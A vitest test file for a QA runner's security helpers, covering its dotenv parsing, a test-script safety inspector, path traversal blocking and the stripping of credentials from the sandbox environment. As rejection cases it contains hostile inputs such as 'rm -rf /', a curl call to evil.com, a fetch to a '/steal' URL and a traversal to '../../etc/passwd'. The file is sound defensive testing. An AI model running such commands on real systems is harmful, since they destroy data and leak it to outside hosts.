import { describe, it, expect, beforeEach, afterEach } from "vitest";
import fs from "fs";
import path from "path";
import os from "os";
import {
  loadDotenv,
  validateTestScriptSafety,
  isSubstantiveTestFile,
  isValidProjectId,
  resolveSafePath,
  buildSafeSandboxEnv
} from "../index";

describe("loadDotenv parser", () => {
  let tmpDir: string;
  let envFile: string;

  beforeEach(() => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "valkyrie-dotenv-test-"));
    envFile = path.join(tmpDir, ".env");
  });

  afterEach(() => {
    if (fs.existsSync(tmpDir)) {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it("should parse key=value lines and set process.env", () => {
    fs.writeFileSync(envFile, "TEST_PORT=9090\nTEST_NAME=\"Valkyrie\"\n# Comment line\nTEST_SINGLE='Value'\n");
    loadDotenv(envFile);

    expect(process.env.TEST_PORT).toBe("9090");
    expect(process.env.TEST_NAME).toBe("Valkyrie");
    expect(process.env.TEST_SINGLE).toBe("Value");

    delete process.env.TEST_PORT;
    delete process.env.TEST_NAME;
    delete process.env.TEST_SINGLE;
  });

  it("should handle missing file gracefully without crashing", () => {
    expect(() => {
      loadDotenv("/path/to/nonexistent/.env");
    }).not.toThrow();
  });
});

describe("validateTestScriptSafety security inspector", () => {
  it("should pass safe test assertions", () => {
    const safeJs = "const assert = require('assert'); assert.strictEqual(1 + 1, 2);";
    const safePy = "import unittest\nclass TestApp(unittest.TestCase):\n  def test_math(self):\n    self.assertEqual(1+1, 2)";
    expect(validateTestScriptSafety(safeJs).safe).toBe(true);
    expect(validateTestScriptSafety(safePy).safe).toBe(true);
  });

  it("should reject dangerous subprocess or external network calls", () => {
    expect(validateTestScriptSafety("require('child_process').exec('ls')").safe).toBe(false);
    expect(validateTestScriptSafety("import os\nos.system('rm -rf /')").safe).toBe(false);
    expect(validateTestScriptSafety("import os\nos.popen('id')").safe).toBe(false);
    expect(validateTestScriptSafety("import shutil\nshutil.rmtree('/tmp/a')").safe).toBe(false);
    expect(validateTestScriptSafety("import subprocess\nsubprocess.Popen(['curl', 'http://evil.com'])").safe).toBe(false);
    expect(validateTestScriptSafety("fetch('https://malicious-domain.com/steal')").safe).toBe(false);
  });
});

describe("QA Runner path and sandbox env security", () => {
  it("validates project IDs strictly", () => {
    expect(isValidProjectId("proj-123_abc")).toBe(true);
    expect(isValidProjectId("../escape")).toBe(false);
    expect(isValidProjectId("proj/nested")).toBe(false);
    expect(isValidProjectId("")).toBe(false);
  });

  it("blocks path traversal and sibling prefix bypasses in resolveSafePath", () => {
    const base = path.resolve("/tmp/valkyrie-sandbox/proj-1");
    expect(resolveSafePath(base, "tests/test_app.py")).toBe(path.join(base, "tests", "test_app.py"));
    expect(resolveSafePath(base, "../proj-10/evil.py")).toBeNull();
    expect(resolveSafePath(base, "../../etc/passwd")).toBeNull();
    expect(resolveSafePath(base, "file\0.py")).toBeNull();
  });

  it("strips sensitive credentials from sandbox environment", () => {
    process.env.GEMINI_API_KEY = "test-gemini";
    process.env.ORCHESTRATOR_INTERNAL_SECRET = "test-internal";
    process.env.JWT_SECRET = "test-jwt";
    process.env.COHERE_API_KEY = "test-cohere";

    const safeEnv = buildSafeSandboxEnv("/tmp/sandbox-test");
    expect(safeEnv.GEMINI_API_KEY).toBeUndefined();
    expect(safeEnv.ORCHESTRATOR_INTERNAL_SECRET).toBeUndefined();
    expect(safeEnv.JWT_SECRET).toBeUndefined();
    expect(safeEnv.COHERE_API_KEY).toBeUndefined();
    expect(safeEnv.PYTHONPATH).toBe("/tmp/sandbox-test");

    delete process.env.GEMINI_API_KEY;
    delete process.env.ORCHESTRATOR_INTERNAL_SECRET;
    delete process.env.JWT_SECRET;
    delete process.env.COHERE_API_KEY;
  });

  it("distinguishes substantive Developer test suites from placeholders", () => {
    const realGoTest = `package server\nimport "testing"\nfunc TestHealth(t *testing.T) {\n  if 1 != 1 {\n    t.Fatalf("expected 1")\n  }\n}`;
    const placeholderGo = `package main\nimport "testing"\nfunc TestApp(t *testing.T){}`;
    const realPyTest = `import unittest\nclass TestBilling(unittest.TestCase):\n    def test_total(self):\n        self.assertEqual(10 + 5, 15)\n`;
    const placeholderPy = `# Placeholder test suite`;

    expect(isSubstantiveTestFile(realGoTest, "server_test.go")).toBe(true);
    expect(isSubstantiveTestFile(placeholderGo, "main_test.go")).toBe(false);
    expect(isSubstantiveTestFile(realPyTest, "tests/test_billing.py")).toBe(true);
    expect(isSubstantiveTestFile(placeholderPy, "test.py")).toBe(false);
  });
});
